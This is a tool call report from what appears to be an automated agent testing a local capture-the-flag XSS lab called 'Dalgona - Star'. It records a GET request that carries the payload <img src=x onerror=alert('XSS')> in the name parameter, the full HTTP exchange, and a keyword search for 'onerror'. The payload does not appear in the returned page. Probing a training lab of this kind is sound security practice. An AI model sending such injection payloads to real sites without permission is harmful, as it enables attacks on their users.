# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: probe_img_tag_injection
- **Call ID**: 3EL5AUuR4r5rwAwddiQfVSv98An

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: onerror
method: GET
query-params: name=<img src=x onerror=alert('XSS')>
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32787/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32787/page)
[info] request packet (228 bytes):
GET /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:32787
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32787 is open
[info] dns: 252ns, connect: 135.673µs, server: 159.637051ms, total: 160.896905ms
[info] response: HTTP/1.0 200 OK (body size: 918)
[info] request packet [size:228] saved to /home/djx/yakit-projects/temp/http-request-1785332386.txt
[info] response packet [size:1073] saved to /home/djx/yakit-projects/temp/http-response-2353704709.txt
[info] response packet (1073 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 05:07:45 GMT
Content-Length: 918


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_star.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: onerror
``````````

## STDERR

(empty)
